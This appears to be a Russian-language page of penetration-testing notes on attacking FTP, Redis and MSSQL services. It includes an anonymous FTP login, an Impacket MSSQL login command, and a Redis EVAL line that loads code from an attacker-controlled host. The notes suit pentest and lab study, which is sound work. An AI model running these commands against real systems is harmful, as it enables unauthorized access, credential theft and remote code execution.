[← назад](README.md)

# Другие сервисы

## FTP
```bash
ftp ftp://<target>
# анонимный логин: anonymous / пустой пароль или любой email
```

## Redis (часто без аутентификации → RCE через `EVAL`/modules)
```bash
redis-cli -h <target>
# внутри, если доступна Lua eval и NFS/SMB share смонтирован:
EVAL "dofile('//<attacker-ip>/test')" 0
```

## MSSQL (через Impacket)
```bash
impacket-mssqlclient -windows-auth -debug <domain>/<user>:<password>@<target>
```
Если доступен `xp_cmdshell` — см.
[Foothold → msfvenom/shells](../05-foothold/README.md) и
[AD → lateral movement](../04-active-directory/lateral-movement.md).

## Общий принцип
Любой безпарольный/слабопарольный сервис (Redis, SMB guest, anonymous FTP,
MSSQL со слабым `sa`/service-аккаунтом) — первая цель: оттуда либо читаются
конфиги с кредами, либо напрямую получается выполнение кода.
